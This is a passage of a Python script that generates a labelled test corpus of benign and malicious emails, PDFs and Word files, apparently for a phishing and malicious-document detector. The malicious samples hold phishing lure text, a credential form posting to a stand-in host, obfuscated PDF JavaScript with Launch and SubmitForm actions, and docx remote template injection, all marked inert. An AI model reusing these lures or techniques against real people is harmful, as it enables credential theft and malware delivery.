        ("Date", when.strftime(rfc)),
        ("Message-ID", "<20261118104209.c3a91b0d55@dana-laptop.office.example.com>"),
        ("X-Mailer", "Mozilla Thunderbird 128.4.0"),
        ("Content-Language", "en-GB"),
    ]
    write(os.path.join(OUT, "benign/email/team-lunch.eml"), mime_message(headers, text, html, [
        ("team-lunch.ics", "text/calendar", ics.encode()),
        ("thai-garden-menu.png", "image/png", tiny_png()),
    ], "lunch2026"))

    # ------------------------------------------------------------ benign: quarterly report
    when = ts(2026, 10, 9, 16, 5, 51)
    text = """Hello all,

Attached is the Q3 2026 quarterly report together with the underlying figures.
Highlights: revenue up 8% quarter on quarter, operating costs flat, and the
new Lisbon office opened on schedule.

The full report is also on the finance wiki:
https://docs.example.org/finance/reports/q3-2026
Previous quarters: https://docs.example.org/finance/reports/

Questions to me or to finance@example.com before the review meeting on
Thursday 15 October.

Best regards,
Raj Patel
Finance Director, Example Corp
"""
    html = """<html><body>
<p>Hello all,</p>
<p>Attached is the <b>Q3 2026 quarterly report</b> together with the underlying figures.
Highlights: revenue up 8% quarter on quarter, operating costs flat, and the new Lisbon office opened on schedule.</p>
<p>The full report is also on the <a href="https://docs.example.org/finance/reports/q3-2026">finance wiki</a>
(<a href="https://docs.example.org/finance/reports/">previous quarters</a>).</p>
<p>Questions to me or to <a href="mailto:finance@example.com">finance@example.com</a> before the review meeting on Thursday 15 October.</p>
<p>Best regards,<br>Raj Patel<br>Finance Director, Example Corp</p>
</body></html>"""
    headers = [
        ("Return-Path", "<raj.patel@example.com>"),
        ("Delivered-To", "alice.nguyen@example.com"),
        received("mx.example.com", "mail-out1.example.com", "198.51.100.32", when + timedelta(seconds=3), "ESMTPS", "91ab33c0de", "alice.nguyen@example.com"),
        received("mail-out1.example.com", "exch01.corp.example.com", "192.168.20.12", when + timedelta(seconds=1), "ESMTPS", "2f8e6a11b4"),
        received("exch01.corp.example.com", "fin-ws02.corp.example.com", "192.168.30.21", when, "MAPI", "7c5d0e9f13"),
        ("Authentication-Results", "mx.example.com;\n\tspf=pass smtp.mailfrom=example.com;\n\tdkim=pass header.d=example.com header.s=sel2026;\n"
                                   "\tdmarc=pass (p=QUARANTINE) header.from=example.com"),
        ("DKIM-Signature", "v=1; a=rsa-sha256; c=relaxed/relaxed; d=example.com; s=sel2026;\n\th=from:to:subject:date:message-id;\n"
                           "\tbh=Q2l0eUhhbGxSZXBvcnRCb2R5SGFzaFNhbXBsZTAwMDE=;\n\tb=TETRATRACESAMPLEdkimSignatureValueNotRealButWellFormedfedcba9876543210"),
        ("From", '"Raj Patel" <raj.patel@example.com>'),
        ("To", '"Leadership" <leadership@example.com>'),
        ("Cc", '"Alice Nguyen" <alice.nguyen@example.com>, "Finance" <finance@example.com>'),
        ("Subject", "Q3 2026 quarterly report"),
        ("Date", when.strftime(rfc)),
        ("Message-ID", "<7c5d0e9f13.20261009160551@exch01.corp.example.com>"),
        ("X-Mailer", "Microsoft Outlook 16.0"),
        ("Thread-Topic", "Q3 2026 quarterly report"),
        ("Importance", "normal"),
    ]
    write(os.path.join(OUT, "benign/email/quarterly-report.eml"), mime_message(headers, text, html, [
        ("quarterly-report.pdf", "application/pdf", benign_pdf()),
        ("q3-figures.csv", "text/csv", Q3_CSV.encode()),
    ], "q3report"))

    # ------------------------------------------------------------ malicious: invoice phish
    when = ts(2026, 11, 24, 1, 58, 33)
    text = """Microsoft 365 Billing

Dear customer,

Your payment is overdue. Invoice INV-88412 for 1,249.00 USD could not be charged
and your account will be suspended within 24 hours.

Review and pay the invoice now: http://invoice-pay.top/gate.php?inv=88412&u=alice.nguyen
Download a copy: http://203.0.113.50/invoice/INV-88412.zip

The invoice (invoice.pdf.exe) and payment details are attached.

Microsoft Billing Department
"""
    html = """<html><head><meta charset="utf-8"></head><body style="font-family:Segoe UI,Arial">
<img src="http://invoice-pay.top/assets/ms-logo.png" width="108" alt="Microsoft">
<h2>Your payment is overdue</h2>
<p>Dear customer,</p>
<p>Invoice <b>INV-88412</b> for <b>1,249.00 USD</b> could not be charged. <span style="color:red">Your account will be suspended
within 24 hours</span> unless the payment is completed immediately.</p>
<p><a href="http://invoice-pay.top/gate.php?inv=88412&amp;u=alice.nguyen">https://portal.microsoft.com</a></p>
<p>Or <a href="http://203.0.113.50/invoice/INV-88412.zip">download a copy of the invoice</a>.</p>
<p>Questions? <a href="http://micros0ft-support.top/help">support.microsoft.com</a></p>
<p style="font-size:10px;color:#999"><a href="http://invoice-pay.top/unsub.php?u=alice.nguyen">Unsubscribe</a> |
Microsoft Corporation, One Microsoft Way, Redmond, WA</p>
<img src="http://invoice-pay.top/t.gif?u=alice.nguyen&amp;c=88412" width="1" height="1">
</body></html>"""
    headers = [
        ("Return-Path", "<bounce-88412@micros0ft-support.top>"),
        ("Delivered-To", "alice.nguyen@example.com"),
        received("mx.example.com", "mail.micros0ft-support.top", "198.51.100.77", when + timedelta(seconds=9), "ESMTP", "a77e0c1f02", "alice.nguyen@example.com"),
        received("mail.micros0ft-support.top", "vps-2291.hosting.invalid", "203.0.113.50", when + timedelta(seconds=2), "ESMTP", "x1y2z3w4v5"),
        received("vps-2291.hosting.invalid", "localhost", "127.0.0.1", when, "SMTP", "0b9c8d7e6f"),
        ("Authentication-Results", "mx.example.com;\n\tspf=fail (sender IP is 198.51.100.77) smtp.mailfrom=micros0ft-support.top;\n"
                                   "\tdkim=none (message not signed) header.d=none;\n\tdmarc=fail action=quarantine header.from=micros0ft-support.top"),
        ("Received-SPF", "Fail (mx.example.com: domain of micros0ft-support.top does not designate 198.51.100.77 as permitted sender)"),
        ("From", '"billing@microsoft.com" <billing@micros0ft-support.top>'),
        ("Reply-To", "<invoice.desk.0x7731@gmail.com>"),
        ("To", "<alice.nguyen@example.com>"),
        ("Subject", "URGENT: Invoice INV-88412 payment overdue - account will be suspended"),
        ("Date", when.strftime(rfc)),
        ("Message-ID", "<0b9c8d7e6f.88412@vps-2291.hosting.invalid>"),
        ("X-Mailer", "PHPMailer 6.1.4 (https://github.com/PHPMailer/PHPMailer)"),
        ("X-Originating-IP", "[203.0.113.50]"),
        ("X-Priority", "1 (Highest)"),
    ]
    dde = third_party_bytes("malicious/documents/dde-test.docx")
    write(os.path.join(OUT, "malicious/email/invoice-phish.eml"), mime_message(headers, text, html, [
        ("invoice.pdf.exe", "application/octet-stream", EICAR.encode()),
        ("payment-details.docx", "application/vnd.openxmlformats-officedocument.wordprocessingml.document", dde),
    ], "inv88412"))

    # ------------------------------------------------------------ malicious: password reset phish
    when = ts(2026, 11, 25, 7, 3, 12)
    puny = "exämple-sso.com".encode("idna").decode()
    form = f"""<!DOCTYPE html>
<!-- TetraTrace training sample: inert credential-harvesting page. The form posts to a
     documentation address (203.0.113.50, RFC 5737) that does not exist. -->
<html><head><title>Example Corp - Single Sign-On</title></head>
<body style="font-family:Arial">
<h3>Example Corp Single Sign-On</h3>
<p>Your password expires today. Verify your account to keep access.</p>
<form method="POST" action="http://203.0.113.50/collect.php">
  <input type="hidden" name="src" value="mail-reset-1125">
  <label>Email <input name="login" value="alice.nguyen@example.com"></label><br>
  <label>Password <input name="pass" type="password"></label><br>
  <button type="submit">Verify</button>
</form>
<script>/* inert: nothing is sent unless the form is submitted */ var next = "https://{puny}/done";</script>
</body></html>
"""
    text = f"""Example Corp IT Service Desk

Your password expires today. To avoid losing access to email and VPN you must
verify your account within 24 hours.

Reset your password here: https://{puny}/reset?user=alice.nguyen
Alternative link: http://203.0.113.50/sso/reset

If you cannot open the link, open the attached form (reset-form.html).

IT Service Desk
"""
    html = f"""<html><body>
<p><b>Example Corp IT Service Desk</b></p>
<p>Your password expires today. To avoid losing access to email and VPN you must
<b>verify your account</b> within 24 hours.</p>
<p><a href="https://{puny}/reset?user=alice.nguyen">Reset password</a></p>
<p><a href="http://203.0.113.50/sso/reset">Alternative link</a></p>
<p>If you cannot open the link, open the attached form.</p>
<p>IT Service Desk</p>
</body></html>"""
    headers = [
        ("Return-Path", "<noreply@helpdesk-example.top>"),
        ("Delivered-To", "alice.nguyen@example.com"),
        received("mx.example.com", "smtp.helpdesk-example.top", "203.0.113.51", when + timedelta(seconds=5), "ESMTP", "5e5e1d2c3b", "alice.nguyen@example.com"),
        received("smtp.helpdesk-example.top", "unknown", "203.0.113.50", when, "ESMTPA", "aa00bb11cc"),
        ("Authentication-Results", "mx.example.com;\n\tspf=softfail (domain does not designate 203.0.113.51) smtp.mailfrom=helpdesk-example.top;\n"
                                   "\tdkim=fail (signature did not verify) header.d=helpdesk-example.top;\n\tdmarc=fail header.from=helpdesk-example.top"),
        ("From", '"IT Service Desk" <it-servicedesk@helpdesk-example.top>'),
        ("Reply-To", "<it-servicedesk@helpdesk-example.top>"),
        ("To", "<alice.nguyen@example.com>"),
        ("Subject", "Action required: your password expires today"),
        ("Date", when.strftime(rfc)),
        ("Message-ID", "<aa00bb11cc@smtp.helpdesk-example.top>"),
        ("X-Mailer", "Microsoft Outlook 16.0"),
    ]
    write(os.path.join(OUT, "malicious/email/password-reset.eml"), mime_message(headers, text, html, [
        ("reset-form.html", "text/html", form.encode()),
    ], "pwreset"))


# =============================================================================== documents
def pdf_escape(s):
    return s.replace("\\", "\\\\").replace("(", "\\(").replace(")", "\\)")


def pdf_stream(data, extra=b""):
    return b"<< /Length %d %s>>\nstream\n" % (len(data), extra) + data + b"\nendstream"


def pdf_page_text(lines, top=740):
    out = [b"BT", b"/F2 18 Tf", b"72 %d Td" % top, b"22 TL", b"(%s) Tj" % pdf_escape(lines[0]).encode(), b"/F1 11 Tf", b"16 TL", b"T*"]
    for line in lines[1:]:
        out.append(b"(%s) '" % pdf_escape(line).encode("latin-1"))
    out.append(b"ET")
    return b"\n".join(out)


def pdf_build(objects, info_num, catalog_num=1, file_id=b"0" * 32, header=b"%PDF-1.7"):
    """objects: list of bytes bodies, numbered from 1."""
    out = io.BytesIO()
    out.write(header + b"\n%\xe2\xe3\xcf\xd3\n")
    offsets = []
    for num, body in enumerate(objects, start=1):
        offsets.append(out.tell())
        out.write(b"%d 0 obj\n" % num + body + b"\nendobj\n")
    xref = out.tell()
    out.write(b"xref\n0 %d\n0000000000 65535 f \n" % (len(objects) + 1))
    for off in offsets:
        out.write(b"%010d 00000 n \n" % off)
    out.write(b"trailer\n<< /Size %d /Root %d 0 R /Info %d 0 R /ID [<%s> <%s>] >>\nstartxref\n%d\n%%%%EOF\n"
              % (len(objects) + 1, catalog_num, info_num, file_id, file_id, xref))
    return out.getvalue(), xref


def pdf_info(fields):
    return b"<< " + b" ".join(b"/%s (%s)" % (k.encode(), pdf_escape(v).encode()) for k, v in fields) + b" >>"


def benign_pdf():
    pages = [
        ["Example Corp - Quarterly Report Q3 2026", "Prepared by the Finance team, 9 October 2026", "",
         "1. Summary", "Revenue grew 8% quarter on quarter to 4.82 million USD.", "Operating costs were flat at 3.10 million USD.",
         "The Lisbon office opened on 1 September as planned.", "Headcount rose from 212 to 227.", "",
         "Contents: 2. Revenue  3. Costs  4. Outlook", "", "Online version: https://docs.example.org/finance/reports/q3-2026"],
        ["2. Revenue", "Region          Q2 2026     Q3 2026     Change", "North America   2.11 M      2.30 M      +9%",
         "Europe          1.52 M      1.66 M      +9%", "Asia Pacific    0.83 M      0.86 M      +4%",
         "Total           4.46 M      4.82 M      +8%", "", "Subscription revenue is now 71% of the total.",
         "Churn fell to 1.9% (Q2: 2.4%)."],
        ["3. Costs", "Salaries        2.05 M", "Facilities      0.41 M (includes Lisbon fit-out)", "Cloud hosting   0.38 M",
         "Travel          0.09 M", "Other           0.17 M", "Total           3.10 M", "",
         "Cloud hosting cost per customer dropped 6% after the storage migration."],
        ["4. Outlook", "Q4 2026 target revenue: 5.1 million USD.", "Planned hires: 14 (engineering 9, sales 5).",
         "Budget review: Thursday 15 October 2026, room 4.12.", "", "Contacts: finance@example.com, raj.patel@example.com",
         "Data sources: https://wiki.example.org/finance/data-sources", "", "Internal - Example Corp - page 4 of 4"],
    ]
    n = len(pages)
    objs = [b"<< /Type /Catalog /Pages 2 0 R /PageLayout /OneColumn /Lang (en-GB) >>",
            b"<< /Type /Pages /Count %d /Kids [%s] >>" % (n, b" ".join(b"%d 0 R" % (5 + 2 * i) for i in range(n))),
            b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>",
            b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica-Bold /Encoding /WinAnsiEncoding >>"]
    for i, lines in enumerate(pages):
        objs.append(b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 3 0 R /F2 4 0 R >> >> /Contents %d 0 R >>" % (6 + 2 * i))
        objs.append(pdf_stream(pdf_page_text(lines)))
    objs.append(pdf_info([("Title", "Quarterly Report Q3 2026"), ("Author", "Raj Patel"), ("Subject", "Example Corp financial results, Q3 2026"),
                          ("Keywords", "finance, quarterly, Q3, 2026"), ("Creator", "LibreOffice Writer 24.8"),
                          ("Producer", "LibreOffice 24.8 PDF export"), ("CreationDate", "D:20261009150212+00'00'"),
                          ("ModDate", "D:20261009155930+00'00'")]))
    data, _ = pdf_build(objs, info_num=len(objs), file_id=b"5a1c0e4b9d3f7a2268e1c0b4a9d3e7f1")
    return data


def malicious_pdf():
    js = b"""// TetraTrace training sample: inert. It only shows an alert box.
var p = ['ht', 'tp:', '//in', 'voice-pay', '.top/', 'gate.php'];
var u = p.join('');
var pad = unescape('%u4141%u4141%u4141%u4141'); // looks like spray padding; unused
app.alert('TetraTrace test document: this PDF is a harmless detection sample.');
// this.submitForm(u);  disabled on purpose
"""
    embedded = (b"Invoice INV-88412 details (TetraTrace sample attachment, plain text)\n"
                b"Amount: 1,249.00 USD\nPay at: http://invoice-pay.top/gate.php?inv=88412\n")
    content = pdf_page_text([
        "INVOICE INV-88412", "Microsoft 365 Business Premium - annual renewal", "Amount due: 1,249.00 USD",
        "Due date: 24 November 2026 (OVERDUE)", "", "This document is protected. Click 'View secure document' below",
        "or enable content to display the invoice.", "", "[ View secure document ]      [ Pay now ]", "",
        "Payment portal: http://invoice-pay.top/gate.php?inv=88412", "Support: billing@micros0ft-support.top"])
    objs = [
        # 1 catalog: runs JavaScript when opened, plus names tree with JS and an embedded file
        b"<< /Type /Catalog /Pages 2 0 R /OpenAction 6 0 R /Names 9 0 R /AcroForm 12 0 R >>",
        b"<< /Type /Pages /Count 1 /Kids [4 0 R] >>",
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
        # 4 page with an open action (/AA) and three annotations
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 3 0 R /F2 3 0 R >> >>"
        b" /Contents 5 0 R /Annots [10 0 R 11 0 R 13 0 R] /AA << /O 7 0 R >> >>",
        pdf_stream(content),
        # 6 obfuscated name: /J#61vaScript is /JavaScript
        b"<< /Type /Action /S /J#61vaScript /JS 8 0 R >>",
        b"<< /Type /Action /S /JavaScript /JS (app.alert\\('Loading secure invoice...'\\);) >>",
        pdf_stream(js),
        b"<< /JavaScript 14 0 R /EmbeddedFiles 15 0 R >>",
        # 10 link: URI to the phishing site
        b"<< /Type /Annot /Subtype /Link /Rect [72 520 260 540] /Border [0 0 0]"
        b" /A << /S /URI /URI (http://invoice-pay.top/gate.php?inv=88412) >> >>",
        # 11 link: Launch action (runs a program); the command only echoes text
        b"<< /Type /Annot /Subtype /Link /Rect [72 560 260 580] /Border [0 0 0]"
        b" /A << /S /Launch /Win << /F (cmd.exe) /P (/c echo TetraTrace harmless test sample) >> >> >>",
        b"<< /Fields [13 0 R] >>",
        # 13 button widget that submits the form to a remote server
        b"<< /Type /Annot /Subtype /Widget /FT /Btn /Ff 65536 /T (paynow) /Rect [300 520 420 540] /P 4 0 R"
        b" /A << /S /SubmitForm /F << /FS /URL /F (http://invoice-pay.top/collect.php) >> /Flags 4 >> >>",
        b"<< /Names [(init) 6 0 R] >>",
        b"<< /Names [(invoice-details.txt) 16 0 R] >>",
        b"<< /Type /Filespec /F (invoice-details.txt) /UF (invoice-details.txt) /Desc (Invoice details) /EF << /F 17 0 R >> >>",
        pdf_stream(embedded, b"/Type /EmbeddedFile /Subtype /text#2Fplain /Params << /Size %d /ModDate (D:20261123224512Z) >> " % len(embedded)),
        pdf_info([("Title", "Invoice INV-88412"), ("Author", "Billing Department"), ("Subject", "Overdue invoice"),
                  ("Creator", "Microsoft Word for Microsoft 365"), ("Producer", "Microsoft: Print To PDF"),
                  ("CreationDate", "D:20261123224512+00'00'"), ("ModDate", "D:20261123224512+00'00'")]),
    ]
    file_id = b"9e107d9d372bb6826bd81d3542a419d6"
    data, xref = pdf_build(objs, info_num=18, file_id=file_id)
    # Incremental update: the metadata was rewritten later by a different tool.
    info2 = pdf_info([("Title", "Invoice INV-88412"), ("Author", "Billing Department"), ("Subject", "Overdue invoice"),
                      ("Creator", "Microsoft Word for Microsoft 365"), ("Producer", "PyPDF2 1.26.0"),
                      ("CreationDate", "D:20261123224512+00'00'"), ("ModDate", "D:20261124013001+00'00'")])
    off = len(data)
    upd = b"18 0 obj\n" + info2 + b"\nendobj\n"
    xref2 = off + len(upd)
    upd += (b"xref\n0 1\n0000000000 65535 f \n18 1\n%010d 00000 n \ntrailer\n<< /Size 19 /Root 1 0 R /Info 18 0 R /Prev %d"
            b" /ID [<%s> <%s>] >>\nstartxref\n%d\n%%%%EOF\n" % (off, xref, file_id, file_id, xref2))
    return data + upd


def docx(paragraphs, core, app_company="Example Corp", settings_rels=None, doc_rels=()):
    """Minimal valid WordprocessingML package. paragraphs: [(style or None, text)]."""
    W = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
    R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
    PR = "http://schemas.openxmlformats.org/package/2006/relationships"

    def esc(s):
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
    body = []
    for style, text in paragraphs:
        ppr = f'<w:pPr><w:pStyle w:val="{style}"/></w:pPr>' if style else ""
        body.append(f'<w:p>{ppr}<w:r><w:t xml:space="preserve">{esc(text)}</w:t></w:r></w:p>')
    document = (f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<w:document xmlns:w="{W}" xmlns:r="{R}"><w:body>'
                + "".join(body) + '<w:sectPr><w:pgSz w:w="11906" w:h="16838"/></w:sectPr></w:body></w:document>')
    styles = (f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<w:styles xmlns:w="{W}">'
              '<w:style w:type="paragraph" w:default="1" w:styleId="Normal"><w:name w:val="Normal"/></w:style>'
              '<w:style w:type="paragraph" w:styleId="Title"><w:name w:val="Title"/><w:rPr><w:b/><w:sz w:val="40"/></w:rPr></w:style>'
              '<w:style w:type="paragraph" w:styleId="Heading1"><w:name w:val="heading 1"/><w:rPr><w:b/><w:sz w:val="28"/></w:rPr></w:style>'
              '<w:style w:type="paragraph" w:styleId="ListBullet"><w:name w:val="List Bullet"/></w:style></w:styles>')
    settings = (f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<w:settings xmlns:w="{W}" xmlns:r="{R}">'
                + ('<w:attachedTemplate r:id="rId1"/>' if settings_rels else "") + '<w:defaultTabStop w:val="720"/></w:settings>')
    ctypes = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
              '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
              '<Default Extension="xml" ContentType="application/xml"/>'
              '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
              '<Override PartName="/word/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.styles+xml"/>'
              '<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>'
              '<Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>'
              '<Override PartName="/docProps/app.xml" ContentType="application/vnd.openxmlformats-officedocument.extended-properties+xml"/></Types>')
    rels = (f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<Relationships xmlns="{PR}">'
            f'<Relationship Id="rId1" Type="{R}/officeDocument" Target="word/document.xml"/>'
            '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/>'
            f'<Relationship Id="rId3" Type="{R}/extended-properties" Target="docProps/app.xml"/></Relationships>')
    doc_rel_xml = "".join(f'<Relationship Id="rId{10 + i}" Type="{R}/hyperlink" Target="{t}" TargetMode="External"/>' for i, t in enumerate(doc_rels))
    doc_rels_xml = (f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<Relationships xmlns="{PR}">'
                    f'<Relationship Id="rId1" Type="{R}/styles" Target="styles.xml"/>'
                    f'<Relationship Id="rId2" Type="{R}/settings" Target="settings.xml"/>{doc_rel_xml}</Relationships>')
    core_xml = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<cp:coreProperties '
                'xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" '
                'xmlns:dcterms="http://purl.org/dc/terms/" xmlns:dcmitype="http://purl.org/dc/dcmitype/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">'
                f'<dc:title>{esc(core["title"])}</dc:title><dc:subject>{esc(core["subject"])}</dc:subject>'
                f'<dc:creator>{esc(core["creator"])}</dc:creator><cp:keywords>{esc(core["keywords"])}</cp:keywords>'
                f'<dc:description>{esc(core["description"])}</dc:description><cp:lastModifiedBy>{esc(core["modified_by"])}</cp:lastModifiedBy>'
                f'<cp:revision>{core["revision"]}</cp:revision>'
                f'<dcterms:created xsi:type="dcterms:W3CDTF">{core["created"]}</dcterms:created>'
                f'<dcterms:modified xsi:type="dcterms:W3CDTF">{core["modified"]}</dcterms:modified></cp:coreProperties>')
    words = sum(len(t.split()) for _, t in paragraphs)
    app_xml = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties">'
               f'<Application>{core.get("application", "Microsoft Office Word")}</Application><AppVersion>16.0000</AppVersion>'
               f'<Company>{app_company}</Company><Pages>1</Pages><Words>{words}</Words><Paragraphs>{len(paragraphs)}</Paragraphs>'
               f'<TotalTime>{core.get("edit_minutes", 42)}</TotalTime><Template>Normal.dotm</Template></Properties>')
    parts = [("[Content_Types].xml", ctypes), ("_rels/.rels", rels), ("word/document.xml", document),
             ("word/styles.xml", styles), ("word/settings.xml", settings), ("word/_rels/document.xml.rels", doc_rels_xml),
             ("docProps/core.xml", core_xml), ("docProps/app.xml", app_xml)]
    if settings_rels:
        parts.append(("word/_rels/settings.xml.rels",
                      f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<Relationships xmlns="{PR}">'
                      f'<Relationship Id="rId1" Type="{R}/attachedTemplate" Target="{settings_rels}" TargetMode="External"/></Relationships>'))
    stamp = datetime.fromisoformat(core["modified"].replace("Z", "+00:00")).timetuple()[:6]
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, content in parts:
            info = zipfile.ZipInfo(name, date_time=stamp)
            info.compress_type = zipfile.ZIP_DEFLATED
            zf.writestr(info, content)
    return buf.getvalue()


def build_documents():
    write(os.path.join(OUT, "benign/documents/quarterly-report.pdf"), benign_pdf())
    paragraphs = [
        ("Title", "Platform team - weekly meeting notes"),
        (None, "Date: Monday 2 November 2026, 09:30-10:15, room 3.04 and video call"),
        (None, "Attendees: Alice Nguyen (chair), Bob Martins, Carol Osei, Dana Whitfield, Raj Patel (finance, item 4)"),
        ("Heading1", "1. Release 4.2"),
        ("ListBullet", "Release candidate 3 passed regression tests on Friday; ship date stays Tuesday 10 November."),
        ("ListBullet", "Bob to update the changelog at https://wiki.example.org/platform/releases/4.2 by Thursday."),
        ("Heading1", "2. Infrastructure"),
        ("ListBullet", "Rotate the VPN certificates before 30 November (owner: Carol)."),
        ("ListBullet", "Nightly backups to backup01.corp.example.com ran clean all week; restore test planned for 12 November."),
        ("ListBullet", "Storage migration finished; old NAS fs-old.corp.example.com is read-only and will be retired in December."),
        ("Heading1", "3. Hiring"),
        ("ListBullet", "Two backend engineer interviews this week; feedback in the hiring tracker."),
        ("Heading1", "4. Budget"),
        ("ListBullet", "Raj confirmed the Q4 cloud budget (380k USD). Details: https://docs.example.org/finance/budget-q4-2026"),
        ("Heading1", "Actions"),
        ("ListBullet", "Alice: book the team lunch for 20 November."),
        ("ListBullet", "Carol: certificate rotation plan to the team by 9 November."),
        ("ListBullet", "Dana: share the on-call rota for December."),
        (None, "Next meeting: Monday 9 November 2026, 09:30."),
    ]
    write(os.path.join(OUT, "benign/documents/meeting-notes.docx"), docx(paragraphs, {
        "title": "Platform team weekly meeting notes", "subject": "Meeting notes 2026-11-02", "creator": "Alice Nguyen",
        "keywords": "meeting, platform, release 4.2", "description": "Weekly platform team sync", "modified_by": "Bob Martins",
        "revision": 7, "created": "2026-11-02T09:28:00Z", "modified": "2026-11-02T11:04:00Z", "edit_minutes": 38}))

    write(os.path.join(OUT, "malicious/documents/invoice-js.pdf"), malicious_pdf())
    paragraphs = [
        ("Title", "Remittance advice"),
        (None, "Payment reference: INV-88412"),
        (None, "This document was created in an earlier version of Microsoft Office. To view the content, click Enable Editing and then Enable Content."),
        (None, "Bank details are loaded from the secure template server."),
        (None, "Payment portal: http://invoice-pay.top/gate.php?inv=88412"),
    ]
    write(os.path.join(OUT, "malicious/documents/remittance-template.docx"), docx(paragraphs, {
        "title": "Remittance advice", "subject": "INV-88412", "creator": "Administrator", "keywords": "invoice",
        "description": "", "modified_by": "user", "revision": 2, "created": "2026-11-23T22:31:00Z",
        "modified": "2026-11-23T22:33:00Z", "edit_minutes": 2},
        app_company="", settings_rels="http://invoice-pay.top/templates/remittance.dotm",
        doc_rels=["http://invoice-pay.top/gate.php?inv=88412"]))


# =============================================================================== logs
def syslog_time(t):
    return t.strftime("%b %d %H:%M:%S").replace(" 0", "  ", 1) if t.day < 10 else t.strftime("%b %d %H:%M:%S")


class LogWriter:
    def __init__(self, host, seed):
        self.host, self.rng, self.lines = host, random.Random(seed), []
        self.pid = 1000

    def add(self, t, proc, msg, pid=None):
        if pid is None:
            self.pid += self.rng.randrange(1, 40)
            pid = self.pid
        self.lines.append((t, f"{syslog_time(t)} {self.host} {proc}[{pid}]: {msg}"))

    def text(self):
        return "\n".join(line for _, line in sorted(self.lines, key=lambda x: x[0])) + "\n"


def normal_day(log, day, users, rng):
    """Cron, logins with keys from the LAN, sudo apt, logouts."""
    for hour in range(24):
        t = day + timedelta(hours=hour, minutes=17)
        log.add(t, "CRON", "pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)")
        log.add(t, "CRON", "(root) CMD (   cd / && run-parts --report /etc/cron.hourly)", pid=log.pid)
        log.add(t + timedelta(seconds=1), "CRON", "pam_unix(cron:session): session closed for user root", pid=log.pid)
    log.add(day + timedelta(hours=2, minutes=30), "CRON", "(backup) CMD (/usr/local/bin/backup.sh --nightly)")
    for user, ip, start_hour in users:
        t = day + timedelta(hours=start_hour, minutes=rng.randrange(0, 50), seconds=rng.randrange(60))
        if rng.random() < 0.25:  # a typo first
            log.add(t - timedelta(seconds=9), "sshd", f"Failed password for {user} from {ip} port {rng.randrange(40000, 60000)} ssh2")
        port = rng.randrange(40000, 60000)
        log.add(t, "sshd", f"Accepted publickey for {user} from {ip} port {port} ssh2: ED25519 SHA256:{base64.b64encode(hashlib.sha256(user.encode()).digest()).decode()[:43]}")
        sshd = log.pid
        log.add(t, "sshd", f"pam_unix(sshd:session): session opened for user {user}(uid={1000 + len(user)}) by {user}(uid=0)", pid=sshd)
        log.add(t, "systemd-logind", f"New session {rng.randrange(100, 999)} of user {user}.")
        if user in ("alice", "carol"):
            st = t + timedelta(minutes=rng.randrange(3, 40))
            cmd = rng.choice(["/usr/bin/apt update", "/usr/bin/apt upgrade -y", "/usr/bin/systemctl restart nginx",
                              "/usr/bin/journalctl -u backup --since today", "/usr/bin/systemctl status postgresql"])
            log.add(st, "sudo", f"   {user} : TTY=pts/{rng.randrange(0, 4)} ; PWD=/home/{user} ; USER=root ; COMMAND={cmd}")
            log.add(st, "sudo", f"pam_unix(sudo:session): session opened for user root(uid=0) by {user}(uid={1000 + len(user)})", pid=log.pid)
            log.add(st + timedelta(seconds=rng.randrange(2, 90)), "sudo", "pam_unix(sudo:session): session closed for user root", pid=log.pid)
        end = t + timedelta(hours=rng.randrange(1, 7), minutes=rng.randrange(60))
        log.add(end, "sshd", f"Received disconnect from {ip} port {port}:11: disconnected by user", pid=sshd)
        log.add(end, "sshd", f"pam_unix(sshd:session): session closed for user {user}", pid=sshd)


def access_line(ip, t, method, path, status, size, ref, ua):
    return f'{ip} - - [{t.strftime("%d/%b/%Y:%H:%M:%S +0000")}] "{method} {path} HTTP/1.1" {status} {size} "{ref}" "{ua}"'


BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
